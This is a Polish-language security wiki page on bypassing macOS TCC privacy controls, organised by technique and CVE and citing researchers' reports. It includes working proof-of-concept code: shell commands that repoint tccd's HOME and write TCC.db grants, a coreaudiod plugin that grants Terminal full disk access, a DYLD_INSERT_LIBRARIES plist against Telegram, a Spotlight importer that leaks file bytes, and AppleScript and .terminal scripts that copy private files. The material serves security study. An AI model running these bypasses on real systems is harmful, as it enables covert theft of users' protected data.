# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Obejścia TCC w macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Informacje o przechowywaniu uprawnień TCC oraz przypisywaniu nadawcy i odbiorcy w Automatyzacji znajdziesz w [omówieniu TCC w macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Według funkcjonalności

### <span class="translation-source-anchor" id="write-bypass"></span>Obejście zapisu

To nie jest obejście, tak po prostu działa TCC: **nie chroni przed zapisem**. Jeśli Terminal **nie ma dostępu do odczytu Biurka użytkownika, nadal może w nim zapisywać**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

Do nowego **pliku** dodawany jest **atrybut rozszerzony `com.apple.macl`** , aby przyznać **aplikacji, która go utworzyła** , dostęp do odczytu.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>Clickjacking TCC

Można **umieścić okno nad monitem TCC** , aby skłonić użytkownika do **zaakceptowania** go bez jego wiedzy. Przykład działania znajdziesz w [TCC-ClickJacking](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Żądanie TCC pod dowolną nazwą

Atakujący może **tworzyć aplikacje o dowolnej nazwie** (np. Finder, Google Chrome...) w pliku **`Info.plist`** i sprawić, by żądały dostępu do lokalizacji chronionej przez TCC. Użytkownik będzie sądził, że o dostęp prosi prawdziwa aplikacja.\
Ponadto można **usunąć prawdziwą aplikację z Docka i umieścić tam fałszywą**, aby po kliknięciu fałszywej aplikacji (która może używać tej samej ikony) mogła ona wywołać prawdziwą aplikację, poprosić o uprawnienia TCC i uruchomić złośliwe oprogramowanie, sprawiając, że użytkownik uwierzy, iż o dostęp poprosiła prawdziwa aplikacja.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Więcej informacji i PoC:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Obejście przez SSH

Domyślnie połączenie przez **SSH miało dostęp do „Pełnego dostępu do dysku”**. Aby to wyłączyć, trzeba pozostawić je na liście, ale je dezaktywować (usunięcie z listy nie odbiera tych uprawnień):<sup>[[2]](#references)</sup>

![Żądanie TCC pod dowolną nazwą — obejście przez SSH: Domyślnie połączenie przez SSH miało dostęp do „Pełnego dostępu do dysku”. Aby to wyłączyć, trzeba pozostawić je na liście, ale je dezaktywować (usunięcie z listy...](<../../../../../images/image (1077).png>)

Tutaj znajdziesz przykłady złośliwego oprogramowania, które **potrafiło ominąć tę ochronę**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Pamiętaj, że obecnie, aby móc włączyć SSH, potrzebujesz **Pełnego dostępu do dysku**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Obsługa rozszerzeń — CVE-2022-26767

Atrybut **`com.apple.macl`** jest nadawany plikom, aby przyznać **określonej aplikacji uprawnienia do ich odczytu.** Atrybut ten jest ustawiany podczas **przeciągania\&upuszczania** pliku na aplikację, lub gdy użytkownik **klika dwukrotnie** plik, aby otworzyć go w **domyślnej aplikacji**.

Dlatego użytkownik mógłby **zarejestrować złośliwą aplikację** do obsługi wszystkich rozszerzeń i wywołać Launch Services, aby **otworzyć** dowolny plik (dzięki czemu złośliwa aplikacja uzyska uprawnienia do jego odczytu).<sup>[[23]](#references)</sup>

### iCloud

Uprawnienie **`com.apple.private.icloud-account-access`** umożliwia komunikację z usługą XPC **`com.apple.iCloudHelper`** , która **udostępnia tokeny iCloud**.

**iMovie** i **Garageband** miały to uprawnienie oraz inne, które na to pozwalały.

Więcej **informacji** o wykorzystaniu tego uprawnienia do **uzyskania tokenów iCloud** znajdziesz w prelekcji: [**#OBTS v5.0: „What Happens on your Mac, Stays on Apple's iCloud?!” — Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Wyciekanie danych z importerów Spotlight za pośrednictwem nazw powiadomień Darwin

Importer Spotlight może odczytać plik przekazany przez Spotlight do jego wywołania zwrotnego `GetMetadataForFile`, nawet jeśli zwykły proces bez pełnego dostępu do dysku nie może go odczytać. W odróżnieniu od [wstrzyknięcia kodu do procesu autoryzowanego przez TCC](../macos-tcc-credential-and-data-theft.md) wymaga to lokalnego dostępu umożliwiającego zainstalowanie importera oraz pasującego zdarzenia indeksowania Spotlight. Importer działa w piaskownicy, ale powiadomienia Darwin zawierające wyłącznie nazwę mogą przekazywać bajty do odbiorcy poza tą piaskownicą. Jest to kanał wycieku danych, a nie sposób na uzyskanie uprawnień roota ani dowolnego dostępu do plików z poziomu importera.<sup>[[24]](#references)</sup>

Zadeklaruj typ pliku docelowego w sekcji `CFBundleDocumentTypes` → `LSItemContentTypes` pliku `Info.plist` importera, a następnie zainstaluj pakiet w `~/Library/Spotlight/` lub w `Contents/Library/Spotlight/` aplikacji. Sprawdź rejestrację za pomocą `mdimport -L`. Sekcja [Importer Spotlight](../../../../macos-auto-start-locations.md#spotlight-plugins) omawia umiejscowienie pakietu oraz dopasowywanie typów plików. Importer otrzymuje tylko pliki, dla których Spotlight go wybierze; istniejący importer ma zazwyczaj pierwszeństwo. W macOS 26 Tahoe polecenie `mdimport -i` nie wymuszało niezawodnie natychmiastowego indeksowania rekurencyjnego w opisanych testach, natomiast `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` zlecało ponowne importowanie typów UTI obsługiwanych przez ten importer.<sup>[[24]](#references)</sup>

Aby przetestować kanał, uruchom poza piaskownicą nasłuchujący proces za pomocą `notifyutil -w TEST_TEST_TEST`, a następnie wyślij powiadomienie przy użyciu `CFNotificationCenterGetDarwinNotifyCenter()`, obiektu `NULL` oraz `userInfo`. W przeciwieństwie do powiadomienia rozproszonego z ładunkiem `userInfo`, powiadomienie Darwin zawiera tylko nazwę. W przypadku danych binarnych zarejestruj zewnętrznego odbiorcę dla nazw dziesiętnych od `0` do `255` za pomocą `notify_register_dispatch`; przypisz każdemu wywołaniu zwrotnemu wartość bajtu odpowiadającą jego rejestracji. W ramach `GetMetadataForFile` odczytaj wyłącznie ścieżkę `pathToFile` przekazaną przez Spotlight i wysyłaj każdy bajt jako dziesiętną nazwę powiadomienia:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Odbiorca odtwarza sekwencję bajtów, zamiast samodzielnie odczytywać plik chroniony przez TCC. Opublikowany PoC odzyskał pierwsze 64 bajty pliku `knowledgeC.db` z terminala bez FDA, przy włączonym SIP w macOS 26. Jest to kanał o małej przepustowości, nieprzydatny do niezawodnego kopiowania dużych ilości danych: Spotlight może nie indeksować lub nie indeksować ponownie pliku docelowego, a równoczesne instancje importera mogą przeplatać strumienie powiadomień. Inne mechanizmy przekraczania granic piaskownicy opisano w [Debugowanie i obchodzenie piaskownicy macOS](../../macos-sandbox/macos-sandbox-debug-and-bypass/).<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Automatyzacja

Aplikacja z uprawnieniem **`kTCCServiceAppleEvents`** będzie mogła **sterować innymi aplikacjami**. Oznacza to, że może **nadużywać uprawnień przyznanych innym aplikacjom**.<sup>[[2]](#references)</sup>

Więcej informacji o skryptach Apple znajdziesz tutaj:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Na przykład jeśli aplikacja ma **uprawnienie do automatyzacji w przypadku `iTerm`**, na przykład w tym przykładzie **`Terminal`** ma dostęp do iTerm:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>W przypadku iTerm

Terminal, który nie ma pełnego dostępu do dysku (FDA), może wywołać iTerm, który go ma, i użyć go do wykonania działań:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>W przypadku Findera

Albo jeśli aplikacja ma dostęp do Findera, może uruchomić taki skrypt:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Ze względu na działanie aplikacji

### <span class="translation-source-anchor" id="cve-20209934---tcc"></span>CVE-2020–9934 — TCC <a href="#c19b" id="c19b"></a>

Demon **tccd** działający w przestrzeni użytkownika używa zmiennej **środowiskowej** **`HOME`** , aby uzyskać dostęp do bazy danych TCC użytkownika znajdującej się pod adresem: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Zgodnie z [tym wpisem na Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) i ponieważ demon TCC działa za pośrednictwem `launchd` w domenie bieżącego użytkownika, możliwe jest **kontrolowanie wszystkich zmiennych środowiskowych** mu przekazywanych.<sup>[[19]](#references)</sup>\
W związku z tym **atakujący może ustawić zmienną środowiskową `$HOME`** w **`launchctl`** , aby wskazywała na **kontrolowany** **katalog**, **ponownie uruchomić** demona **TCC** , a następnie **bezpośrednio zmodyfikować bazę danych TCC** , aby przyznać sobie **wszystkie dostępne uprawnienia TCC** , bez wyświetlania użytkownikowi żadnego monitu.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 — Notatki

Notatki miały dostęp do lokalizacji chronionych przez TCC, ale nowa notatka była **zapisywana w niechronionej lokalizacji**. Dlatego atakujący mógł poprosić aplikację Notatki o skopiowanie chronionego pliku do notatki, a następnie uzyskać dostęp do skopiowanych danych z niechronionej lokalizacji:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 — Translokacja

Plik binarny `/usr/libexec/lsd`, korzystający z biblioteki `libsecurity_translocate`, miał uprawnienie `com.apple.private.nullfs_allow`, które pozwalało mu tworzyć montowanie **nullfs** , a także uprawnienie `com.apple.private.tcc.allow` z **`kTCCServiceSystemPolicyAllFiles`** , umożliwiające dostęp do wszystkich plików.

Można było dodać atrybut kwarantanny do „Library”, wywołać usługę XPC **`com.apple.security.translocation`** , a następnie mapować Library na **`$TMPDIR/AppTranslocation/d/d/Library`** , skąd można było **uzyskać dostęp** do wszystkich dokumentów znajdujących się w Library.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 — wyścig z dowiązaniem symbolicznym FileProvider

Aplikacje przekazujące operacje na plikach **uprzywilejowanemu procesowi pomocniczemu** (w tym przypadku **`fileproviderd`** / `Files.app`) kopiują lub przenoszą elementy **w imieniu użytkownika**, więc kopiowanie odbywa się z uprawnieniami procesu pomocniczego, a nie wywołującego.

Jamf Threat Labs wykazało, że sprawdzanie dowiązania symbolicznego przed wykonaniem operacji można **wyprzedzić w wyścigu**: zamiast umieścić dowiązanie symboliczne w **ostatnim** elemencie ścieżki (który jest sprawdzany), atakujący podmienia **pośredni** katalog w ścieżce **już po rozpoczęciu kopiowania**. Uprzywilejowany proces pomocniczy podąża następnie za kontrolowanym przez atakującego dowiązaniem i odczytuje lub zapisuje dane w lokalizacjach chronionych przez TCC **bez wyświetlenia jakiegokolwiek monitu**.<sup>[[5]](#references)</sup>

Katalogi, których ścieżki **nie** chroni losowy identyfikator UUID (na przykład `~/Library/Mobile Documents/com~apple~CloudDocs`), są najłatwiejszym celem, ponieważ atakujący może przewidzieć pełną ścieżkę i przeprowadzić atak wyścigu.

> [!TIP]
> Oto ogólny wzorzec, którego należy szukać: **każdy uprzywilejowany proces, który więcej niż raz rozwiązuje ścieżkę** (sprawdzenie, a następnie użycie albo osobne rozwiązywanie ścieżek źródłowej i docelowej przez `rename()`/`copyfile()`) może zostać zaatakowany przez podmianę katalogu w środku ścieżki. Okno podatności zamykają dopiero `O_NOFOLLOW_ANY`, użycie `openat()` na już otwartym deskryptorze katalogu (FD) albo `realpath()` i ponowna walidacja.

Więcej informacji w [**opracowaniu Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` można skompilować z opcją `SQLITE_ENABLE_SQLLOG`, która dodaje mechanizm logowania sterowany zmiennymi środowiskowymi ([źródłowy plik `test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – dla **każdej otwartej bazy danych** w `path` zapisywana jest **kopia pliku bazy danych** oraz log instrukcji SQL (katalog musi już istnieć).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – twórz **nową kopię za każdym razem** , gdy baza danych jest otwierana lub dołączana, zamiast ponownie używać istniejącej.
- **`SQLITE_SQLLOG_CONDITIONAL`** – loguj połączenie tylko wtedy, gdy obok głównej bazy danych istnieje plik `<database>-sqllog`.

Jeśli uda ci się wstrzyknąć tę zmienną do procesu z uprawnieniem **FDA** , który otwiera bazy SQLite, proces bez problemu **skopiuje te chronione bazy danych** do katalogu, który kontrolujesz. Ponieważ nazwa pliku docelowego pochodzi z danych kontrolowanych przez atakującego, **podstawiony w miejscu docelowym dowiązanie symboliczne** zmienia ten sam mechanizm w **dowolny zapis do pliku** z uprawnieniami procesu docelowego.

### **SQLITE_AUTO_TRACE**

Jeśli ustawiono zmienną środowiskową **`SQLITE_AUTO_TRACE`** , biblioteka **`libsqlite3.dylib`** rozpocznie **rejestrowanie** wszystkich zapytań SQL. Z tej biblioteki korzystało wiele aplikacji, więc można było rejestrować wszystkie ich zapytania SQLite.<sup>[[22]](#references)</sup>

Kilka aplikacji Apple korzystało z tej biblioteki, aby uzyskiwać dostęp do informacji chronionych przez TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Poszukiwanie zapisów do plików sterowanych zmiennymi środowiskowymi

Dwa poprzednie przykłady ilustrują tę samą ogólną technikę, dlatego warto poszukać kolejnych: **frameworki ładowane do aplikacji z uprawnieniami TCC często udostępniają zmienne środowiskowe debugowania lub logowania, które powodują utworzenie przez proces pliku pod ścieżką kontrolowaną przez wywołującego**.

Procedura wyszukiwania:

1. Wybierz cel z uprawnieniem FDA lub innym cennym uprawnieniem TCC (`Music`, `TV`, `Terminal`, agenty MDM...) i wypisz powiązane z nim frameworki (`otool -L`, `vmmap`).
2. Przeszukaj te frameworki pod kątem ciągów `getenv`: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Ustaw kandydackie zmienne za pomocą `launchctl setenv NAME /path/you/control`, uruchom aplikację i obserwuj, co robi z systemem plików, używając `fs_usage -w -f filesys <pid>` lub `sudo fs_usage | grep <path>`.
4. Jeśli proces **tworzy lub zmienia nazwę** pliku w twoim katalogu, masz możliwość zapisu: wskaż jako lokalizację docelową dowiązanie symboliczne (albo ścigaj się o podmianę katalogu pośredniego, jak w opisanym wyżej CVE-2024-44131), aby przekierować zapis do `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Ograniczają to dwie kwestie. Po pierwsze, **zmienne `DYLD_*` są ignorowane przez pliki binarne z włączonym utwardzonym środowiskiem uruchomieniowym** , chyba że aplikacja zawiera uprawnienie [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) („wartość logiczna, która określa, czy na aplikację mogą wpływać zmienne środowiskowe dynamicznego konsolidatora, których można użyć do wstrzyknięcia kodu do procesu aplikacji”) — zob. też [Notarization: utwardzone środowisko uruchomieniowe](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Po drugie, Apple usuwa poszczególne zmienne debugowania frameworków, gdy zostaną zgłoszone, więc zmienna działająca w jednej wersji macOS często znika w następnej. Jeśli aplikacja po ustawieniu tej zmiennej po cichu odmawia uruchomienia, uznaj, że ta zmienna została już odfiltrowana.<sup>[[7]](#references)[[8]](#references)</sup>

Zobacz [Przejęcie dyld w macOS i DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md), aby poznać podobną sztuczkę z użyciem zmiennych linkera.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Zdalny pulpit Apple

Jako root możesz włączyć tę usługę, a **agent ARD uzyska pełny dostęp do dysku** , co użytkownik może następnie wykorzystać, aby skłonić go do skopiowania nowej **bazy danych użytkownika TCC**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Przez **NFSHomeDirectory**

TCC używa bazy danych w folderze HOME użytkownika do kontrolowania dostępu do zasobów przypisanych do tego użytkownika; znajduje się ona pod adresem **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Jeśli więc użytkownikowi uda się ponownie uruchomić TCC ze zmienną środowiskową $HOME wskazującą na **inny folder**, może utworzyć nową bazę danych TCC w **/Library/Application Support/com.apple.TCC/TCC.db** i nakłonić TCC do przyznania dowolnych uprawnień TCC dowolnej aplikacji.

> [!TIP]
> Pamiętaj, że Apple używa ustawienia zapisanego w profilu użytkownika w atrybucie **`NFSHomeDirectory`** jako **wartości `$HOME`**; jeśli więc przejmiesz kontrolę nad aplikacją, która może modyfikować tę wartość (**`kTCCServiceSystemPolicySysAdminFiles`**), możesz **wykorzystać** tę opcję do obejścia TCC.

### <span class="translation-source-anchor" id="cve-20209934---tcc-1"></span>[CVE-2020–9934 — TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 — Narzędzie katalogowe](#cve-2020-27937-directory-utility-1)

### <span class="translation-source-anchor" id="cve-2021-30970---powerdir"></span>CVE-2021-30970 — Powerdir

**Pierwszy POC** używa [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) i [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/), aby zmodyfikować folder **HOME** użytkownika.

1. Pobierz obiekt blob _csreq_ dla aplikacji docelowej.
2. Umieść fałszywy plik _TCC.db_ z wymaganymi uprawnieniami i obiektem blob _csreq_ .
3. Wyeksportuj wpis użytkownika w Directory Services za pomocą [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Zmodyfikuj wpis w Directory Services, aby zmienić katalog domowy użytkownika.
5. Zaimportuj zmodyfikowany wpis w Directory Services za pomocą [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Zatrzymaj _tccd_ użytkownika i uruchom ponownie ten proces.

Drugi POC wykorzystywał **`/usr/libexec/configd`** , który miał uprawnienie `com.apple.private.tcc.allow` o wartości `kTCCServiceSystemPolicySysAdminFiles`.\
Można było uruchomić **`configd`** z opcją **`-t`** ; atakujący mógł wskazać **własny pakiet do załadowania**. W związku z tym exploit **zastępuje** metodę **`dsexport`** i **`dsimport`** służącą do zmiany katalogu domowego użytkownika wstrzyknięciem kodu do **`configd`**.

Więcej informacji znajdziesz w [**oryginalnym raporcie**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Przez wstrzykiwanie do procesu

Istnieją różne techniki wstrzykiwania kodu do procesu i wykorzystywania jego uprawnień TCC:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Ponadto najczęściej spotykanym sposobem wstrzykiwania do procesu w celu obejścia TCC są **wtyczki (ładowanie bibliotek)**.\
Wtyczki to dodatkowy kod, zwykle w postaci bibliotek lub plików plist, który jest **ładowany przez główną aplikację** i wykonywany w jej kontekście. Dlatego jeśli główna aplikacja miała dostęp do plików objętych ograniczeniami TCC (dzięki przyznanym uprawnieniom lub uprawnieniom entitlements), **własny kod również będzie mieć do nich dostęp**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 — Directory Utility

Aplikacja `/System/Library/CoreServices/Applications/Directory Utility.app` miała uprawnienie **`kTCCServiceSystemPolicySysAdminFiles`**, ładowała wtyczki z rozszerzeniem **`.daplug`** i **nie korzystała z utwardzonego środowiska uruchomieniowego** .

Aby wykorzystać tę lukę CVE, **`NFSHomeDirectory`** zostaje **zmieniony** (z wykorzystaniem poprzedniego uprawnienia), aby **przejąć bazę danych TCC użytkownika** i ominąć TCC.

Więcej informacji znajdziesz w [**oryginalnym raporcie**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2020-29621---coreaudiod"></span>CVE-2020-29621 — Coreaudiod

Plik binarny **`/usr/sbin/coreaudiod`** miał uprawnienia `com.apple.security.cs.disable-library-validation` oraz `com.apple.private.tcc.manager`. Pierwsze z nich **umożliwiało wstrzykiwanie kodu** , a drugie zapewniało dostęp do **zarządzania TCC**.

Ten plik binarny umożliwiał ładowanie **wtyczek firm trzecich** z folderu `/Library/Audio/Plug-Ins/HAL`. Dzięki temu można było **załadować wtyczkę i wykorzystać uprawnienia TCC** za pomocą tego PoC:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Więcej informacji znajdziesz w [**oryginalnym raporcie**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Wtyczki warstwy abstrakcji urządzeń (DAL)

Aplikacje systemowe otwierające strumień z kamery za pośrednictwem Core Media I/O (aplikacje z uprawnieniem **`kTCCServiceCamera`**) ładują **wtyczki w ramach procesu** , które znajdują się w `/Library/CoreMediaIO/Plug-Ins/DAL` (nieobjętym ograniczeniami SIP).

Wystarczy umieścić tam bibliotekę ze standardowym **konstruktorem** , aby **wstrzyknąć kod**.

Kilka aplikacji Apple było podatnych na ten problem.

### Firefox

Aplikacja Firefox miała uprawnienia `com.apple.security.cs.disable-library-validation` oraz `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Więcej informacji o tym, jak łatwo to wykorzystać, znajdziesz w [**oryginalnym raporcie**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Plik binarny `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` miał uprawnienia **`com.apple.private.tcc.allow`** oraz **`com.apple.security.get-task-allow`**, które umożliwiały wstrzyknięcie kodu do procesu i wykorzystanie uprawnień TCC.

### CVE-2023-26818 - Telegram

Telegram miało uprawnienia **`com.apple.security.cs.allow-dyld-environment-variables`** i **`com.apple.security.cs.disable-library-validation`**, więc można było je wykorzystać, aby **uzyskać dostęp do jego uprawnień** , na przykład do nagrywania za pomocą kamery. Możesz [**znaleźć ładunek w opisie**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Zwróć uwagę, że aby użyć zmiennej środowiskowej do załadowania biblioteki, utworzono **własny plik plist** w celu wstrzyknięcia tej biblioteki, a do jej uruchomienia użyto **`launchctl`** :<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Za pomocą wywołań open

Możliwe jest wywołanie **`open`** nawet w sandboxie

### <span class="translation-source-anchor" id="terminal-scripts"></span>Skrypty Terminala

Dość często przyznaje się Terminalowi **pełny dostęp do dysku (FDA)**, przynajmniej na komputerach używanych przez osoby z branży technicznej. Możliwe jest też uruchamianie za jego pomocą skryptów **`.terminal`** .

Skrypty **`.terminal`** to pliki plist, takie jak ten, z poleceniem do wykonania w kluczu **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Aplikacja może zapisać skrypt Terminala w lokalizacji takiej jak /tmp i uruchomić go poleceniem takim jak:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
